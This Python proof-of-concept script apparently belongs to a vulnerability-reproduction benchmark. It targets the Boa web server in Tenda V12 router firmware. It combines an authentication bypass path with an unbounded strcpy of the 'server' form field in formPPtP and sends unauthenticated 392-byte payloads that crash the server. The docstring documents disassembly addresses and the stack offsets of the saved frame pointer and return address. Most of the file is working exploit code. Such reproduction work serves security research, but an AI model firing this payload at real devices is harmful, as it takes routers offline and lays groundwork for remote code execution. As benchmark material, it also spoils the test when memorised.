#!/usr/bin/env python3
"""VULN-v12-sweep2-formpptp-server -- Tenda V12 V56.1.1.11 /boaform/formPPtP
"server" parameter stack buffer overflow (unauthenticated reachable).

Component: vendor /bin/boa (Boa/0.93.15, unmodified MIPS32 big-endian), handler
formPPtP @ 0x43a970 (registered via boaFormDefine as /boaform/formPPtP).

Root cause (static, from work/rootfs/bin/boa):
  0x43ab88  jalr  boaGetVar(req, "server", "")     ; no length validation at all
  0x43ab98  addiu $t8, $fp, 0x3c0
  0x43ab9c  addiu $t8, $t8, 8                      ; dst = fp+0x3c8
  0x43aba4  lw    $a1, 0x24($fp)                   ; src  = server value
  0x43abb0  jalr  strcpy                           ; unbounded copy

  formPPtP allocates a 0x558-byte frame:
    0x43a97c  addiu $sp, $sp, -0x558
    0x43a980  sw    $ra, 0x554($sp)
    0x43a984  sw    $fp, 0x550($sp)
  so the saved $fp is 0x550 - 0x3c8 = 0x188 (392) bytes after the copy
  destination and the saved $ra is 0x554 - 0x3c8 = 0x18c (396) bytes after it.

Reachability: the ordinary path /boaform/formPPtP is gated by Boa's
"Auth /boaform/admin" rule (unauthenticated POST -> 302 /admin/login.asp, the
handler never runs).  The auth_authorize prefix-boundary flaw
(REPORT-VULN-v12-misc-authbypass.md) lets the same handler run with no session
through /boaform/adminX/boaform/admin/formPPtP: handleForm() takes the handler
name with strstr(path, "/boaform/admin/") and auth_authorize() is fooled by the
prefix boundary, so any registered boaFormDefine handler is reachable
unauthenticated.  The handler itself has no authentication check.

Flow of this PoC (every request carries the X-Repro-Nonce header):
  0. GET /easySet.html -> 302 login (lab starts unauthenticated)
  1. control A: unauth POST /boaform/formPPtP with the 392-byte payload
     -> 302 login; Boa stays alive (the handler did not run)
  2. control B (boundary): unauth POST through the bypass path with
     server = "A"*391 (NUL ends at fp+0x54f, one byte short of saved $fp)
     -> HTTP 200 and Boa stays alive
  3. trigger: unauth POST through the bypass path with server = "A"*392
     (NUL lands on the saved $fp at fp+0x550) -> connection closed with no
     response; subsequent GET /admin/login.asp connect-failed (Boa dead)
  4. confirmation probes -> Boa process gone

Note: after the trigger Boa is dead and the lab container must be restarted
(docker restart <container>) before running this PoC again — the benchmark
image's supervisor does not restart a crashed Boa.  On a running lab the PoC is
therefore meant to be run once; repro-verify.sh re-runs it on a fresh container.

Usage:
    python3 poc/vuln-v12-sweep2-formpptp-server.py --target http://127.0.0.1:56898
    python3 poc/vuln-v12-sweep2-formpptp-server.py --target 127.0.0.1 --port 56898
"""
import argparse
import json
import os
import socket
import sys
import traceback
import urllib.parse

DIRECT_PATH = "/boaform/formPPtP"
BYPASS_PATH = "/boaform/adminX/boaform/admin/formPPtP"
OFF_SAVED_FP = 0x188          # 392 bytes: (0x550 - 0x3c8)
OFF_SAVED_RA = 0x18c          # 396 bytes: (0x554 - 0x3c8)
SAFE_LEN = OFF_SAVED_FP - 1   # 391 bytes (control)
TRIGGER_LEN = OFF_SAVED_FP    # 392 bytes (NUL lands on saved $fp)


def nonce():
    """Nonce of this verification run (set by repro-verify.sh / capture-pcap.sh)."""
    return os.environ.get("REPRO_NONCE", "").strip()


class Resp:
    def __init__(self, raw):
        self.raw = raw
        self.status = None
        self.headers = {}
        self.body = raw
        if raw.startswith(b"HTTP/"):
            head, _, body = raw.partition(b"\r\n\r\n")
            self.body = body
            lines = head.split(b"\r\n")
            parts = lines[0].split(b" ")
            if len(parts) >= 2 and parts[1].isdigit():
                self.status = int(parts[1])
            for ln in lines[1:]:
                if b":" in ln:
                    k, v = ln.split(b":", 1)
                    self.headers[k.decode("latin1").strip().lower()] = \
                        v.decode("latin1").strip()

    @property
    def location(self):
        return self.headers.get("location", "")

    def text(self, limit=200):
        return self.body[:limit].decode("latin1", "replace").replace("\n", " ")


def http_raw(host, port, method, path, headers=None, body=b"", timeout=8):
    """One HTTP/1.0 request on a fresh socket, no proxy, X-Repro-Nonce attached."""
    hdrs = {"Host": "%s:%s" % (host, port), "Connection": "close"}
    if nonce():
        hdrs["X-Repro-Nonce"] = nonce()
    for k, v in (headers or {}).items():
        hdrs[k] = v
    if body:
        hdrs["Content-Length"] = str(len(body))
    req = ("%s %s HTTP/1.0\r\n" % (method, path)).encode("latin1")
    for k, v in hdrs.items():
        req += ("%s: %s\r\n" % (k, v)).encode("latin1")
    req += b"\r\n" + body
    try:
        with socket.create_connection((host, port), timeout=timeout) as s:
            s.settimeout(timeout)
            s.sendall(req)
            data = b""
            while True:
                try:
                    chunk = s.recv(65536)
                except socket.timeout:
                    break
                if not chunk:
                    break
                data += chunk
        return Resp(data), None
    except Exception as e:
        return None, "%s: %s" % (type(e).__name__, e)


def post_form(host, port, path, fields, timeout=8):
    body = urllib.parse.urlencode(fields, encoding="latin1").encode("latin1")
    return http_raw(host, port, "POST", path,
                    headers={"Content-Type": "application/x-www-form-urlencoded"},
                    body=body, timeout=timeout)


def get(host, port, path, timeout=4):
    return http_raw(host, port, "GET", path, timeout=timeout)


def is_alive(host, port, timeout=1.5):
    r, _ = get(host, port, "/admin/login.asp", timeout=timeout)
    return bool(r is not None and r.status == 200)


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name +
              (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = args.target, args.port
    if args.target.startswith("http://") or args.target.startswith("https://"):
        rest = args.target.split("://", 1)[1].rstrip("/")
        if "/" in rest:
            rest = rest.split("/", 1)[0]
        if ":" in rest:
            host, p = rest.rsplit(":", 1)
            port = int(p)
        else:
            host = rest
    elif port is None and args.target.count(":") == 1:
        host, p = args.target.rsplit(":", 1)
        port = int(p)
    if port is None:
        port = 80
    print("target=%s port=%d path=%s" % (host, port, DIRECT_PATH))

    checks = Checks()

    # 0. baseline: Boa must be up (the lab is restarted after a crash)
    if not checks.add("baseline: GET /admin/login.asp -> 200 (Boa alive)",
                      is_alive(host, port, timeout=4)):
        finish("FAIL", "Boa 未在 %s:%s 响应登录页（服务未就绪或已崩溃）" % (host, port))

    # 1. start unauthenticated
    r, err = get(host, port, "/easySet.html")
    checks.add("setup: lab starts unauthenticated (GET /easySet.html -> 302 login)",
               r is not None and r.status == 302 and "/admin/login.asp" in r.location,
               "status=%s location=%s" % (r.status if r else None,
                                          r.location if r else err))

    # 2. control A: direct path is gated by Boa (handler does not run)
    fields = {"addPPtP": "1", "server": "A" * TRIGGER_LEN,
              "username": "u", "password": "p", "auth": "0",
              "enctype": "0", "defaultgw": "0"}
    r, err = post_form(host, port, DIRECT_PATH, fields)
    checks.add("control A: unauth POST /boaform/formPPtP -> 302 login (handler not reached)",
               r is not None and r.status == 302 and "/admin/login.asp" in r.location
               and is_alive(host, port),
               "status=%s location=%s %s" % (r.status if r else None,
                                             r.location if r else "", err or ""))

    # 3. control B: boundary length 391 (one short of saved $fp) -> 200, Boa alive
    fields_b = dict(fields, server="A" * SAFE_LEN)
    r, err = post_form(host, port, BYPASS_PATH, fields_b)
    ok_b = (r is not None and r.status == 200 and is_alive(host, port))
    checks.add("control B: bypass path + server=%d B (one short of saved $fp) -> 200, Boa alive"
               % SAFE_LEN, ok_b,
               "status=%s body[:80]=%r %s" % (
                   r.status if r else None, r.text(80) if r else "", err or ""))

    # 4. trigger: 392 bytes -> NUL lands on saved $fp at fp+0x550
    r, err = post_form(host, port, BYPASS_PATH, fields)
    closed = (r is None) or (r.status is None)
    checks.add("trigger: bypass path + server=%d B (NUL on saved $fp@fp+0x550) -> connection closed"
               % TRIGGER_LEN, closed,
               "status=%s raw=%d err=%s" % (r.status if r else None,
                                            len(r.raw) if r else 0, err or ""))

    # 5. the Boa process is gone: subsequent requests fail
    dead = True
    probe = []
    for _ in range(3):
        if is_alive(host, port, timeout=1.5):
            dead = False
            probe.append("alive")
            break
        probe.append("connect-failed")
    checks.add("trigger 后 Boa 进程死亡（GET /admin/login.asp 连接失败）", dead,
               "probes=%s" % ",".join(probe))

    if args.json:
        print(json.dumps({"checks": checks.items, "trigger_len": TRIGGER_LEN,
                          "safe_len": SAFE_LEN}, ensure_ascii=False, indent=2))

    ok = checks.all_ok
    evidence = (
        "formPPtP boaGetVar('server') -> strcpy@0x43abb0(dst=fp+0x3c8, src=server) no length check; "
        "frame=0x558 saved $fp@fp+0x550 (offset 0x188=392) / $ra@0x554; "
        "controlA direct path 302 login (blocked); controlB server=391B -> 200 alive; "
        "trigger via /boaform/adminX/boaform/admin/formPPtP server=392B -> connection closed, "
        "then 3x GET /admin/login.asp connect-failed (Boa dead)"
    )
    finish("PASS" if ok else "FAIL", evidence if ok else
           "formPPtP overflow check failed: " + "; ".join(
               i["name"] for i in checks.items if not i["ok"]))


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC 异常: %s: %s" % (type(e).__name__, e))
